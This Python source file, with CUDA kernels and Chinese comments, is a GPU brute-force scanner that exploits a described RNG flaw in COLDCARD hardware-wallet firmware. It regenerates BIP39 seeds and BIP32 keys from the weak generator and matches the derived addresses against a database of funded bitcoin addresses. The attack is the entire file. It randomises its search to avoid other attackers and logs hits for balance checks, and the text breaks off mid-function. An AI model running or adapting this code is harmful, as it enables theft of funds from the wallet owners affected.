# -*- coding: utf-8 -*-
"""
coldcard_hunt.py — COLDCARD Mk2/Mk3 RNG 漏洞的 GPU 全空间扫描器（教学/研究）

漏洞背景（2026-07-30 起在野利用，1800+ BTC 被盗）：
    COLDCARD Mk2/Mk3 固件 4.0.0–4.1.9 的 RNG 回退分支：
    MicroPython Yasmarang（pad=UID^SysTick, n=RTC->TR, d=RTC->SSR）
    XOR libngu Yasmarang（固定常数 pad=0x0a8ce26f, n=69, d=233），
    8 字小端 -> sha256s -> BIP39 24 词 -> PBKDF2-HMAC-SHA512 x2048
    -> BIP32 -> m/44'|49'|84'/0'/0'/0/i -> hash160 -> 查有余额地址库。
    空间 = 2^32 pad x skip 组合（默认 92 个，见 --skips）。
    参考：DK27ss/ColdCard-38M-PoC；CPU 参考实现 vulnscan.py（全部对拍基准）。

实现要点：
    - 复用 gpu_hunt.py 的 CUDA 域运算/EC/SHA256/RIPEMD160/二分查找源码
      （GPU_CUDA_SRC 直接拼接），新写 SHA512/HMAC-SHA512/PBKDF2/BIP39 助记词
      构造/Yasmarang/BIP32 CKDpriv。
    - 单线程单候选：每候选约 4100 次 SHA512 压缩（PBKDF2 2048 轮，dklen=64
      单输出块）+ 15 次 k*G（Jacobian 点分 3 批 Montgomery 批量求逆，共 3 次
      fp_inv）。热点函数 __noinline__ 控制代码体积与栈深。
    - pad 顺序随机化（--shuffle 默认开）：每个 skip 组合从随机 base 起步进扫，
      避免与从 0 顺序扫描的攻击者挤同一段。
    - 断点续跑 coldcard_hunt_state.json（原子写）；命中先落盘
      coldcard_hits_raw.csv 再复核/查余额（崩溃不丢），模式照 gpu_hunt。

用法：
    python coldcard_hunt.py --selftest     # 离线自检（与 hashlib/vulnscan 全量对拍）
    python coldcard_hunt.py --bench        # 基准：报告候选/秒与全空间 ETA
    python coldcard_hunt.py                # 正式扫描（加载 funded20.bin 到显存）
"""

import argparse
import csv
import hashlib
import hmac as hmac_mod
import json
import os
import secrets
import time
from datetime import datetime

import numpy as np

import cupy as cp
import cupy.cuda.compiler as _cp_compiler

import btc_key
from btc_key import N, hash160, entropy_to_mnemonic, private_key_to_wif, \
    decode_segwit_address
from gpu_hunt import (CUDA_SRC as GPU_CUDA_SRC, int_to_limbs, limbs_to_int,
                      build_g_table_np, launch, BLOCK_SIZE, load_db_gpu)
from keyhunt import (FundedDB, BalanceChecker, address_from_key, save_state,
                     DATA_DIR, disable_console_quickedit)
from vulnscan import coldcard_entropy, coldcard_raw32, mnemonic_seed, _ckd, \
    _pub_c, PATHS, _H

STATE_FILE = "coldcard_hunt_state.json"
HITS_FILE = "coldcard_hits.csv"
FULL_PADS = 1 << 32          # pad32 全空间
MAX_HITS_PER_LAUNCH = 4096   # 每次 launch 回传命中上限

# 派生路径定义（path_id -> purpose / 地址类型 / 路径模板），与内核一致
PURPOSES = (44, 49, 84)
ADDR_TYPE = {0: "p2pkh_compressed", 1: "p2sh_p2wpkh", 2: "p2wpkh"}
PATH_STR = {0: "m/44'/0'/0'/0/{}", 1: "m/49'/0'/0'/0/{}", 2: "m/84'/0'/0'/0/{}"}

# DK27ss PoC 演示受害者（vulnscan.py --recover-demo 已验证）
POC = dict(uid32=482101017, rtc_tr=535478, rtc_ssr=256, systick=10244,
           chip_skip=2, mixer_skip=0,
           address="bc1qk92z65wvjhn0ytwgcl08srutq66cpcv7lpdj7h")

# ----------------------------------------------------------------------
# CUDA C++ 源码（追加在 gpu_hunt.CUDA_SRC 之后，复用其 fp_*/jac_*/mul_g/
# sha256_small/ripemd160_32/hash160_small/limbs_to_be/db20_contains）
# ----------------------------------------------------------------------
CC_CUDA_SRC = r"""
// @NIDX_DEFINE@  // 主机编译时注入 #define NIDX n（每路径扫描地址数）

typedef unsigned char u8;

// ------------------------------------------------------------------
// Yasmarang（MicroPython ports/stm32/rng.c 回退 / libngu ngu/random.c）
// 与 vulnscan.Yasmarang 逐行对应（u32 自然回绕即 & 0xFFFFFFFF）
// ------------------------------------------------------------------
struct Yas { u32 pad, n, d, dat; };

__device__ __forceinline__ u32 yas_next(Yas* s) {
    u32 pad = s->pad + s->dat + s->d * s->n;
    pad = (pad << 3) + (pad >> 29);
    s->pad = pad;
    s->n = pad | 2u;
    s->d = s->d ^ ((pad << 31) + (pad >> 1));
    s->dat = (s->dat ^ (pad & 0xFFu) ^ (s->d >> 8) ^ 1u) & 0xFFu;
    return pad ^ (s->d << 5) ^ (pad >> 18) ^ (s->dat << 1);
}

// ngu.random.bytes(32)：8 个字，逐字 chip.next() ^ mixer.next()，小端。
// chip==last 时固件抛 EFAULT 中止建钱包 -> 返回 0（该候选无效）。
__device__ int cc_raw32(u32 pad32, u32 nn, u32 dd, u32 chip_skip,
                        u32 mixer_skip, u8 out[32]) {
    Yas chip = {pad32, nn, dd, 0u};
    Yas mix  = {0x0A8CE26Fu, 69u, 233u, 0u};   // libngu 固定初值
    #pragma unroll 1
    for (u32 i = 0; i < chip_skip; i++) yas_next(&chip);
    #pragma unroll 1
    for (u32 i = 0; i < mixer_skip; i++) yas_next(&mix);
    u32 last = 0;
    #pragma unroll
    for (int w = 0; w < 8; w++) {
        u32 c = yas_next(&chip);
        if (c == last) return 0;
        last = c;
        c ^= yas_next(&mix);
        out[4*w]   = (u8)c;
        out[4*w+1] = (u8)(c >> 8);
        out[4*w+2] = (u8)(c >> 16);
        out[4*w+3] = (u8)(c >> 24);
    }
    return 1;
}

// ------------------------------------------------------------------
// SHA512（64 位字，80 轮；K 表 __constant__）
// ------------------------------------------------------------------
__device__ __constant__ u64 K512[80] = {
    0x428a2f98d728ae22ull,0x7137449123ef65cdull,0xb5c0fbcfec4d3b2full,0xe9b5dba58189dbbcull,
    0x3956c25bf348b538ull,0x59f111f1b605d019ull,0x923f82a4af194f9bull,0xab1c5ed5da6d8118ull,
    0xd807aa98a3030242ull,0x12835b0145706fbeull,0x243185be4ee4b28cull,0x550c7dc3d5ffb4e2ull,
    0x72be5d74f27b896full,0x80deb1fe3b1696b1ull,0x9bdc06a725c71235ull,0xc19bf174cf692694ull,
    0xe49b69c19ef14ad2ull,0xefbe4786384f25e3ull,0x0fc19dc68b8cd5b5ull,0x240ca1cc77ac9c65ull,
    0x2de92c6f592b0275ull,0x4a7484aa6ea6e483ull,0x5cb0a9dcbd41fbd4ull,0x76f988da831153b5ull,
    0x983e5152ee66dfabull,0xa831c66d2db43210ull,0xb00327c898fb213full,0xbf597fc7beef0ee4ull,
    0xc6e00bf33da88fc2ull,0xd5a79147930aa725ull,0x06ca6351e003826full,0x142929670a0e6e70ull,
    0x27b70a8546d22ffcull,0x2e1b21385c26c926ull,0x4d2c6dfc5ac42aedull,0x53380d139d95b3dfull,
    0x650a73548baf63deull,0x766a0abb3c77b2a8ull,0x81c2c92e47edaee6ull,0x92722c851482353bull,
    0xa2bfe8a14cf10364ull,0xa81a664bbc423001ull,0xc24b8b70d0f89791ull,0xc76c51a30654be30ull,
    0xd192e819d6ef5218ull,0xd69906245565a910ull,0xf40e35855771202aull,0x106aa07032bbd1b8ull,
    0x19a4c116b8d2d0c8ull,0x1e376c085141ab53ull,0x2748774cdf8eeb99ull,0x34b0bcb5e19b48a8ull,
    0x391c0cb3c5c95a63ull,0x4ed8aa4ae3418acbull,0x5b9cca4f7763e373ull,0x682e6ff3d6b2b8a3ull,
    0x748f82ee5defb2fcull,0x78a5636f43172f60ull,0x84c87814a1f0ab72ull,0x8cc702081a6439ecull,
    0x90befffa23631e28ull,0xa4506cebde82bde9ull,0xbef9a3f7b2c67915ull,0xc67178f2e372532bull,
    0xca273eceea26619cull,0xd186b8c721c0c207ull,0xeada7dd6cde0eb1eull,0xf57d4f7fee6ed178ull,
    0x06f067aa72176fbaull,0x0a637dc5a2c898a6ull,0x113f9804bef90daeull,0x1b710b35131c471bull,
    0x28db77f523047d84ull,0x32caab7b40c72493ull,0x3c9ebe0a15c9bebcull,0x431d67c49c100d4cull,
    0x4cc5d4becb3e42b6ull,0x597f299cfc657e2aull,0x5fcb6fab3ad6faecull,0x6c44198c4a475817ull
};

__device__ __forceinline__ u64 rotr64(u64 x, int n) {
    return (x >> n) | (x << (64 - n));
}

__device__ __forceinline__ void sha512_iv(u64 st[8]) {
    st[0] = 0x6a09e667f3bcc908ull; st[1] = 0xbb67ae8584caa73bull;
    st[2] = 0x3c6ef372fe94f82bull; st[3] = 0xa54ff53a5f1d36f1ull;
    st[4] = 0x510e527fade682d1ull; st[5] = 0x9b05688c2b3e6c1full;
    st[6] = 0x1f83d9abfb41bd6bull; st[7] = 0x5be0cd19137e2179ull;
}

// 消息调度用 16 字旋转缓冲（全展开后寄存器化），避免 80 字局部数组。
// w16 为已按大端 u64 字装好的消息块（PBKDF2 热点免字节级拼装）。
__device__ void sha512_compress_w(u64 st[8], const u64 w16[16]) {
    u64 w[16];
    #pragma unroll
    for (int i = 0; i < 16; i++) w[i] = w16[i];
    u64 a = st[0], b = st[1], c = st[2], d = st[3];
    u64 e = st[4], f = st[5], g = st[6], h = st[7];
    #pragma unroll
    for (int i = 0; i < 80; i++) {
        if (i >= 16) {
            u64 x = w[(i + 1) & 15];   // w[i-15]
            u64 s0 = rotr64(x, 1) ^ rotr64(x, 8) ^ (x >> 7);
            u64 y = w[(i + 14) & 15];  // w[i-2]
            u64 s1 = rotr64(y, 19) ^ rotr64(y, 61) ^ (y >> 6);
            w[i & 15] += s0 + w[(i + 9) & 15] + s1;  // w[i-16] += s0 + w[i-7] + s1
        }
        u64 S1 = rotr64(e, 14) ^ rotr64(e, 18) ^ rotr64(e, 41);
        u64 ch = (e & f) ^ (~e & g);
        u64 t1 = h + S1 + ch + K512[i] + w[i & 15];
        u64 S0 = rotr64(a, 28) ^ rotr64(a, 34) ^ rotr64(a, 39);
        u64 maj = (a & b) ^ (a & c) ^ (b & c);
        u64 t2 = S0 + maj;
        h = g; g = f; f = e; e = d + t1;
        d = c; c = b; b = a; a = t1 + t2;
    }
    st[0] += a; st[1] += b; st[2] += c; st[3] += d;
    st[4] += e; st[5] += f; st[6] += g; st[7] += h;
}

// 字节块版本：先按大端拼 u64 字再压缩
__device__ void sha512_compress(u64 st[8], const u8* blk) {
    u64 w[16];
    #pragma unroll
    for (int i = 0; i < 16; i++) {
        u64 v = 0;
        #pragma unroll
        for (int j = 0; j < 8; j++) v = (v << 8) | (u64)blk[8*i + j];
        w[i] = v;
    }
    sha512_compress_w(st, w);
}

__device__ __forceinline__ void st_to_be64(const u64 st[8], u8 out[64]) {
    #pragma unroll
    for (int i = 0; i < 8; i++)
        #pragma unroll
        for (int j = 0; j < 8; j++)
            out[8*i + j] = (u8)(st[i] >> (56 - 8*j));
}

// 一次性 SHA512（消息 <= 384 字节，本扫描器够用；__noinline__ 控制代码体积）
__device__ __noinline__ void sha512_small(const u8* msg, int len, u8 out[64]) {
    u64 st[8];
    sha512_iv(st);
    int off = 0;
    #pragma unroll 1
    while (off + 128 <= len) { sha512_compress(st, msg + off); off += 128; }
    u8 buf[256];
    int rem = len - off;
    #pragma unroll 1
    for (int i = 0; i < rem; i++) buf[i] = msg[off + i];
    buf[rem] = 0x80;
    int end = (rem <= 111) ? 128 : 256;
    #pragma unroll 1
    for (int i = rem + 1; i < end; i++) buf[i] = 0;
    u64 bitlen = (u64)len << 3;   // 128 位大端长度，高 64 位为 0
    #pragma unroll
    for (int i = 0; i < 8; i++) buf[end - 1 - i] = (u8)(bitlen >> (8*i));
    sha512_compress(st, buf);
    if (end == 256) sha512_compress(st, buf + 128);
    st_to_be64(st, out);
}

// ------------------------------------------------------------------
// HMAC-SHA512（块长 128 字节）
// ------------------------------------------------------------------
// 密钥预处理：key > 128B 时先 SHA512(key)（助记词通常 >128B，必须处理）。
// 全 u64 字通路（免 128B 逐字节异或循环）。输出 ipad/opad midstate。
__device__ __noinline__ void hmac512_key_mid(const u8* key, int keylen,
                                             u64 ipad[8], u64 opad[8]) {
    u64 kb[16];
    #pragma unroll
    for (int i = 0; i < 16; i++) kb[i] = 0;
    if (keylen > 128) {
        u8 kh[64];
        sha512_small(key, keylen, kh);
        key = kh;
        keylen = 64;
    }
    #pragma unroll 1
    for (int i = 0; i < keylen; i++)
        kb[i >> 3] |= (u64)key[i] << (56 - 8*(i & 7));
    u64 st[8], blk[16];
    sha512_iv(st);
    #pragma unroll
    for (int i = 0; i < 16; i++) blk[i] = kb[i] ^ 0x3636363636363636ull;
    sha512_compress_w(st, blk);
    #pragma unroll
    for (int i = 0; i < 8; i++) ipad[i] = st[i];
    sha512_iv(st);
    #pragma unroll
    for (int i = 0; i < 16; i++) blk[i] = kb[i] ^ 0x5c5c5c5c5c5c5c5cull;
    sha512_compress_w(st, blk);
    #pragma unroll
    for (int i = 0; i < 8; i++) opad[i] = st[i];
}

// 用预算好的 midstate 算 HMAC（消息任意长 <= 384B；热点路径 2 次压缩）。
// 支持 out == msg（原地，msg 先被完整拷入尾部缓冲）。
__device__ __noinline__ void hmac512_mid(const u64 ipad[8], const u64 opad[8],
                                         const u8* msg, int len, u8 out[64]) {
    u64 st[8];
    #pragma unroll
    for (int i = 0; i < 8; i++) st[i] = ipad[i];
    int off = 0;
    #pragma unroll 1
    while (off + 128 <= len) { sha512_compress(st, msg + off); off += 128; }
    u8 buf[256];
    int rem = len - off;
    #pragma unroll 1
    for (int i = 0; i < rem; i++) buf[i] = msg[off + i];
    buf[rem] = 0x80;
    int end = (rem <= 111) ? 128 : 256;
    #pragma unroll 1
    for (int i = rem + 1; i < end; i++) buf[i] = 0;
    // 注意：midstate 已吸收 128B ipad 块，长度字段必须计入
    u64 bitlen = ((u64)len + 128) << 3;
    #pragma unroll
    for (int i = 0; i < 8; i++) buf[end - 1 - i] = (u8)(bitlen >> (8*i));
    sha512_compress(st, buf);
    if (end == 256) sha512_compress(st, buf + 128);
    u8 d[64];
    st_to_be64(st, d);
    // 外层：opad 块(128B) + 64B 内层摘要 = 192B -> 单块，bitlen=1536
    u8 obuf[128];
    #pragma unroll
    for (int i = 0; i < 64; i++) obuf[i] = d[i];
    obuf[64] = 0x80;
    #pragma unroll
    for (int i = 65; i < 128; i++) obuf[i] = 0;
    obuf[126] = 0x06;   // bitlen = 1536
    #pragma unroll
    for (int i = 0; i < 8; i++) st[i] = opad[i];
    sha512_compress(st, obuf);
    st_to_be64(st, out);
}

// ------------------------------------------------------------------
// PBKDF2-HMAC-SHA512（salt 固定 "mnemonic"，2048 轮，单块 64 字节输出）
// U1 = HMAC(salt || BE32(bidx))；Ui = HMAC(U_{i-1})；T = U1^...^U2048
// 热点全 u64 字通路：SHA512 状态字 = 摘要的大端字，内/外层块均为
// “64B 数据 || 0x80 || 0 填充 || 1536”的固定布局，整个 2048 轮循环
// 无任何字节级缓冲拼装（迭代 = 2 次压缩 + XOR）。
// ------------------------------------------------------------------
__device__ __noinline__ void pbkdf2_f(const u64 ipad_[8], const u64 opad_[8],
                                      u32 bidx, u8 out[64]) {
    u64 ip[8], op[8];
    #pragma unroll
    for (int i = 0; i < 8; i++) { ip[i] = ipad_[i]; op[i] = opad_[i]; }
    u64 st[8], U[8], T[8], blk[16];
    // U1："mnemonic"(8B) || BE32(bidx) 共 12B -> 单块，bitlen=(128+12)*8=1120
    #pragma unroll
    for (int i = 0; i < 16; i++) blk[i] = 0;
    blk[0] = 0x6D6E656D6F6E6963ull;               // "mnemonic"
    blk[1] = ((u64)bidx << 32) | 0x80000000ull;   // BE32(bidx) || 0x80
    blk[15] = 1120ull;
    #pragma unroll
    for (int i = 0; i < 8; i++) st[i] = ip[i];
    sha512_compress_w(st, blk);                   // U1 内层
    // U1 外层：H(opad || 内层摘要)。原实现漏了这一步（把内层摘要当 U1，
    // 且 blk 尾部仍为 1120 布局），导致 U2..U2048 全链错位。
    blk[8] = 0x8000000000000000ull;
    blk[15] = 1536ull;                            // (128+64)*8
    #pragma unroll
    for (int i = 0; i < 8; i++) { blk[i] = st[i]; st[i] = op[i]; }
    sha512_compress_w(st, blk);
    #pragma unroll
    for (int i = 0; i < 8; i++) { U[i] = st[i]; T[i] = st[i]; }
    #pragma unroll 1
    for (int it = 1; it < 2048; it++) {
        // 内层：H(ipad || U)
        #pragma unroll
        for (int i = 0; i < 8; i++) { blk[i] = U[i]; st[i] = ip[i]; }
        sha512_compress_w(st, blk);
        // 外层：H(opad || 内层摘要)；摘要字直接作为消息字，blk 常量尾部不变
        #pragma unroll
        for (int i = 0; i < 8; i++) { blk[i] = st[i]; st[i] = op[i]; }
        sha512_compress_w(st, blk);
        #pragma unroll
        for (int i = 0; i < 8; i++) { U[i] = st[i]; T[i] ^= st[i]; }
    }
    st_to_be64(T, out);
}
"""
CC_CUDA_SRC += r"""
// ------------------------------------------------------------------
// BIP39 助记词构造：entropy(32B) || sha256(entropy)[0] 共 264 位，
// 按 11 位切 24 个词索引，查显存词表拼成空格分隔字符串。
// wwords = 词表字节流，woff = 2049 个偏移。返回助记词长度（<=215）。
// ------------------------------------------------------------------
__device__ int build_mnemonic(const u8 ent[32], u8 cs0,
                              const u8* wwords, const u32* woff, u8 out[232]) {
    int pos = 0;
    #pragma unroll 1
    for (int w = 0; w < 24; w++) {
        int bit = w * 11;
        u32 idx = 0;
        #pragma unroll
        for (int b = 0; b < 11; b++) {
            int p = bit + b;
            int byte = p >> 3, bitin = 7 - (p & 7);   // 大端位序
            u8 v = byte < 32 ? ent[byte] : cs0;
            idx = (idx << 1) | ((v >> bitin) & 1u);
        }
        if (w) out[pos++] = ' ';
        u32 a = woff[idx], b2 = woff[idx + 1];
        #pragma unroll 1
        for (u32 j = a; j < b2; j++) out[pos++] = wwords[j];
    }
    return pos;
}

// ------------------------------------------------------------------
// BIP32
// ------------------------------------------------------------------
// 大端 32 字节 -> 8 x u32 小端 limb
__device__ __forceinline__ void be32_to_limbs(const u8* b, u32 v[8]) {
    #pragma unroll
    for (int j = 0; j < 8; j++)
        v[j] = ((u32)b[28-4*j] << 24) | ((u32)b[29-4*j] << 16) |
               ((u32)b[30-4*j] << 8) | (u32)b[31-4*j];
}

// k*G -> 压缩公钥 33 字节（__noinline__：mul_g/fp_inv 体积大，单实例复用）
__device__ __noinline__ void comp_pub(const u32 k[8], const u32* gtab, u8 pub[33]) {
    u32 ax[8], ay[8];
    mul_g(k, gtab, ax, ay);
    pub[0] = 0x02u | (ay[0] & 1u);
    limbs_to_be(ax, pub + 1);
}

// jac_mul_g 的 noinline 封装（批量求逆流程用，避免多实例代码膨胀）
__device__ __noinline__ void jac_mul_g_nl(const u32 k[8], const u32* gtab,
                                          u32 X[8], u32 Y[8], u32 Z[8]) {
    int inf;
    jac_mul_g(k, gtab, X, Y, Z, &inf);   // k != 0 由调用方保证，结果非无穷远
}

// 批量 Jacobian->仿射（Montgomery 技巧：n 点 1 次 fp_inv + 3(n-1) fp_mul）。
// 指针平坦布局，stride 8 limb；n <= 3*NIDX。无效占位点约定 Z=1。
__device__ __noinline__ void batch_inv_affine(u32* X, u32* Y, u32* Z,
                                              u32* AX, u32* AY, int n) {
    u32 ps[3 * NIDX * 8];           // 前缀积
    u32 acc[8] = {1u, 0, 0, 0, 0, 0, 0, 0};
    #pragma unroll 1
    for (int j = 0; j < n; j++) {
        fp_mul(acc, acc, Z + j * 8);
        #pragma unroll
        for (int i = 0; i < 8; i++) ps[j * 8 + i] = acc[i];
    }
    u32 t[8];
    fp_inv(t, acc);
    #pragma unroll 1
    for (int j = n - 1; j >= 0; j--) {
        u32 zi[8];
        if (j) {
            fp_mul(zi, t, ps + (j - 1) * 8);
            fp_mul(t, t, Z + j * 8);
        } else {
            #pragma unroll
            for (int i = 0; i < 8; i++) zi[i] = t[i];
        }
        u32 zi2[8];
        fp_sqr(zi2, zi);
        fp_mul(AX + j * 8, X + j * 8, zi2);
        fp_mul(AY + j * 8, Y + j * 8, zi2);
        fp_mul(AY + j * 8, AY + j * 8, zi);
    }
}

// HMAC 输出 I 应用到节点：k = (IL + k) mod N，chain = IR。
// 返回 0 表示 IL >= N 或 k == 0（概率 ~2^-128，该分支无效跳过）。
__device__ int ckd_apply(const u8 I[64], u32 k[8], u8 chain[32]) {
    u32 il[8];
    be32_to_limbs(I, il);
    if (fp_geq_n(il)) return 0;
    u64 c = 0;
    #pragma unroll
    for (int i = 0; i < 8; i++) {
        u64 t = (u64)k[i] + il[i] + c;
        k[i] = (u32)t; c = t >> 32;
    }
    // k,il < N => 和 < 2N；溢出 2^256 时 (和-N) mod 2^256 与回绕减 N 等价
    if (c || fp_geq_n(k)) fp_sub_n(k);
    if (fp_iszero(k)) return 0;
    #pragma unroll
    for (int i = 0; i < 32; i++) chain[i] = I[32 + i];
    return 1;
}

// CKDpriv hardened：data = 0x00 || k || ser32(i)
__device__ __noinline__ int ckd_h(u32 k[8], u8 chain[32], u32 index) {
    u8 data[37];
    data[0] = 0;
    limbs_to_be(k, data + 1);
    data[33] = (u8)(index >> 24); data[34] = (u8)(index >> 16);
    data[35] = (u8)(index >> 8);  data[36] = (u8)index;
    u64 ip[8], op[8];
    hmac512_key_mid(chain, 32, ip, op);
    u8 I[64];
    hmac512_mid(ip, op, data, 37, I);
    return ckd_apply(I, k, chain);
}

// CKDpriv 非 hardened：data = pub33(父) || ser32(i)（父公钥调用方预算好）
__device__ __noinline__ int ckd_nh(const u8 pub33[33], u32 k[8], u8 chain[32],
                                   u32 index) {
    u8 data[37];
    #pragma unroll
    for (int i = 0; i < 33; i++) data[i] = pub33[i];
    data[33] = (u8)(index >> 24); data[34] = (u8)(index >> 16);
    data[35] = (u8)(index >> 8);  data[36] = (u8)index;
    u64 ip[8], op[8];
    hmac512_key_mid(chain, 32, ip, op);
    u8 I[64];
    hmac512_mid(ip, op, data, 37, I);
    return ckd_apply(I, k, chain);
}

// ------------------------------------------------------------------
// 熵 -> 9 个 20 字节库键（3 路径 x NIDX 地址）
// keys_out 非 NULL：自检模式，写 1B 有效标志 + 9*20B 键（无效叶全 0）；
// 否则：正式模式，逐键查 db20，命中记 (pad, path_id, index)。
// ------------------------------------------------------------------
__device__ void cc_from_entropy(const u8 ent[32], u32 pad_for_hit,
                                const u32* gtab, const u8* wwords,
                                const u32* woff, const u8* db20, u64 n20,
                                u32* hit_count, u32* hits, u32 max_hits,
                                u8* keys_out) {
    if (keys_out) keys_out[0] = 0;
    // BIP39 助记词（校验位 = sha256(entropy)[0]）
    u8 tmp[32];
    sha256_small(ent, 32, tmp);
    u8 mn[232];
    int mnlen = build_mnemonic(ent, tmp[0], wwords, woff, mn);
    // PBKDF2-HMAC-SHA512 x2048 -> 64 字节 seed（dklen=64=hlen，单输出块）
    u64 ip[8], op[8];
    hmac512_key_mid(mn, mnlen, ip, op);
    u8 seed[64];
    pbkdf2_f(ip, op, 1u, seed);
    // BIP32 master = HMAC-SHA512("Bitcoin seed", seed)
    const u8 BTC_SEED[12] = {'B','i','t','c','o','i','n',' ','s','e','e','d'};
    u64 mip[8], mop[8];
    hmac512_key_mid(BTC_SEED, 12, mip, mop);
    u8 I[64];
    hmac512_mid(mip, mop, seed, 64, I);
    u32 mk[8];
    be32_to_limbs(I, mk);
    if (fp_iszero(mk) || fp_geq_n(mk)) return;   // 无效主密钥（~2^-128）
    u8 mch[32];
    #pragma unroll
    for (int i = 0; i < 32; i++) mch[i] = I[32 + i];
    if (keys_out) keys_out[0] = 1;
    const u32 purpose[3] = {44u, 49u, 84u};
    // ---- 1) 3 路径 acct 节点（m/purpose'/0'/0'，全 hardened） ----
    u32 ack[24];            // 3 x 8 limb
    u8 ach[96];             // 3 x 32B chain
    int aok[3];
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        u32 k[8];
        u8 ch[32];
        #pragma unroll
        for (int i = 0; i < 8; i++) k[i] = mk[i];
        #pragma unroll
        for (int i = 0; i < 32; i++) ch[i] = mch[i];
        int ok = ckd_h(k, ch, purpose[pth] | 0x80000000u);
        if (ok) ok = ckd_h(k, ch, 0x80000000u);
        if (ok) ok = ckd_h(k, ch, 0x80000000u);
        aok[pth] = ok;
        #pragma unroll
        for (int i = 0; i < 8; i++) ack[pth * 8 + i] = k[i];
        #pragma unroll
        for (int i = 0; i < 32; i++) ach[pth * 32 + i] = ch[i];
    }
    // ---- 2) acct 公钥：3 个 Jacobian 点批量求逆（省 2 次 fp_inv） ----
    u32 JX[24], JY[24], JZ[24], AX[24], AY[24];
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        if (aok[pth]) {
            jac_mul_g_nl(ack + pth * 8, gtab, JX + pth * 8, JY + pth * 8,
                         JZ + pth * 8);
        } else {   // Z=1 无害占位（该路径结果不用）
            #pragma unroll
            for (int i = 0; i < 8; i++) { JX[pth*8+i] = 0; JY[pth*8+i] = 0;
                                          JZ[pth*8+i] = 0; }
            JZ[pth * 8] = 1u;
        }
    }
    batch_inv_affine(JX, JY, JZ, AX, AY, 3);
    u8 pubA[99];            // 3 x 33B
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        pubA[pth * 33] = 0x02u | (AY[pth * 8] & 1u);
        limbs_to_be(AX + pth * 8, pubA + pth * 33 + 1);
    }
    // ---- 3) change = 0 -> n1 节点（非 hardened，用 acct 公钥） ----
    u32 n1k[24];
    u8 n1c[96];
    int nok[3];
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        nok[pth] = 0;
        if (!aok[pth]) continue;
        u32 k[8];
        u8 ch[32];
        #pragma unroll
        for (int i = 0; i < 8; i++) k[i] = ack[pth * 8 + i];
        #pragma unroll
        for (int i = 0; i < 32; i++) ch[i] = ach[pth * 32 + i];
        nok[pth] = ckd_nh(pubA + pth * 33, k, ch, 0u);
        #pragma unroll
        for (int i = 0; i < 8; i++) n1k[pth * 8 + i] = k[i];
        #pragma unroll
        for (int i = 0; i < 32; i++) n1c[pth * 32 + i] = ch[i];
    }
    // ---- 4) n1 公钥（批量 3 点；index 层 3 地址共用） ----
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        if (nok[pth]) {
            jac_mul_g_nl(n1k + pth * 8, gtab, JX + pth * 8, JY + pth * 8,
                         JZ + pth * 8);
        } else {
            #pragma unroll
            for (int i = 0; i < 8; i++) { JX[pth*8+i] = 0; JY[pth*8+i] = 0;
                                          JZ[pth*8+i] = 0; }
            JZ[pth * 8] = 1u;
        }
    }
    batch_inv_affine(JX, JY, JZ, AX, AY, 3);
    u8 pub1[99];
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        pub1[pth * 33] = 0x02u | (AY[pth * 8] & 1u);
        limbs_to_be(AX + pth * 8, pub1 + pth * 33 + 1);
    }
    // ---- 5) index 层：3 x NIDX 个叶子私钥（非 hardened，用 n1 公钥） ----
    u32 LK[3 * NIDX * 8];
    int lok[3 * NIDX];
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        #pragma unroll 1
        for (int i = 0; i < NIDX; i++) {
            int slot = pth * NIDX + i;
            lok[slot] = 0;
            if (!nok[pth]) continue;
            u32 k[8];
            u8 ch[32];
            #pragma unroll
            for (int j = 0; j < 8; j++) k[j] = n1k[pth * 8 + j];
            #pragma unroll
            for (int j = 0; j < 32; j++) ch[j] = n1c[pth * 32 + j];
            lok[slot] = ckd_nh(pub1 + pth * 33, k, ch, (u32)i);
            #pragma unroll
            for (int j = 0; j < 8; j++) LK[slot * 8 + j] = k[j];
        }
    }
    // ---- 6) 叶公钥（批量 3*NIDX 点求逆，1 次 fp_inv） ----
    u32 LX[3 * NIDX * 8], LY[3 * NIDX * 8], LZ[3 * NIDX * 8];
    u32 LAX[3 * NIDX * 8], LAY[3 * NIDX * 8];
    #pragma unroll 1
    for (int s = 0; s < 3 * NIDX; s++) {
        if (lok[s]) {
            jac_mul_g_nl(LK + s * 8, gtab, LX + s * 8, LY + s * 8, LZ + s * 8);
        } else {
            #pragma unroll
            for (int i = 0; i < 8; i++) { LX[s*8+i] = 0; LY[s*8+i] = 0;
                                          LZ[s*8+i] = 0; }
            LZ[s * 8] = 1u;
        }
    }
    batch_inv_affine(LX, LY, LZ, LAX, LAY, 3 * NIDX);
    // ---- 7) hash160 + 查库/自检输出 ----
    #pragma unroll 1
    for (int pth = 0; pth < 3; pth++) {
        #pragma unroll 1
        for (int i = 0; i < NIDX; i++) {
            int slot = pth * 3 + i;
            u8 key20[20];
            if (lok[slot]) {
                u8 pub[33];
                pub[0] = 0x02u | (LAY[slot * 8] & 1u);
                limbs_to_be(LAX + slot * 8, pub + 1);
                u8 h[20];
                hash160_small(pub, 33, h);
                if (purpose[pth] == 49u) {   // P2SH-P2WPKH: hash160(0x0014||h)
                    u8 sc[22];
                    sc[0] = 0x00u; sc[1] = 0x14u;
                    #pragma unroll
                    for (int j = 0; j < 20; j++) sc[2 + j] = h[j];
                    hash160_small(sc, 22, key20);
                } else {                     // P2PKH 压缩 / P2WPKH：hash160(pub)
                    #pragma unroll
                    for (int j = 0; j < 20; j++) key20[j] = h[j];
                }
            }
            if (keys_out) {
                u8* o = keys_out + 1 + (pth * NIDX + i) * 20;
                #pragma unroll
                for (int j = 0; j < 20; j++) o[j] = lok[slot] ? key20[j] : 0;
                continue;
            }
            if (!lok[slot] || !n20) continue;
            if (db20_contains(db20, n20, key20)) {
                u32 pos = atomicAdd(hit_count, 1u);
                if (pos < max_hits) {
                    u32* e = hits + (size_t)pos * 3;
                    e[0] = pad_for_hit; e[1] = (u32)pth; e[2] = (u32)i;
                }
            }
        }
    }
}

// 单候选全链：Yasmarang 双生成器 -> raw32 -> sha256 -> 熵 -> 派生查库
__device__ void cc_candidate(u32 pad, u32 nn, u32 dd, u32 chip_skip,
                             u32 mixer_skip, const u32* gtab,
                             const u8* wwords, const u32* woff,
                             const u8* db20, u64 n20,
                             u32* hit_count, u32* hits, u32 max_hits) {
    u8 raw[32];
